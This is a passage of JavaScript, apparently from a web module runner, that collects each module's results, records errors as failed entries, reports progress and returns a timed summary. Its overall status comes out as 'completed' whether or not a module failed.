      results.push({ id, label: definition.label, safety: definition.safety, ...result });
      onProgress({ id, label: definition.label, status: result.status, reason: result.reason, findings: result.findings?.length || 0 });
    } catch (error) {
      const reason = String(error?.message || error).split(/\r?\n/)[0].slice(0, 240);
      results.push({ id, label: definition.label, status: "failed", reason, observations: [], findings: [] });
      onProgress({ id, label: definition.label, status: "failed", reason });
    }
  }
  return {
    status: results.some((module) => module.status === "failed") ? "completed" : "completed",
    modules: results,
    duration_ms: Date.now() - started,
  };
}

export const WEB_MODULE_IDS = Object.keys(MODULES);
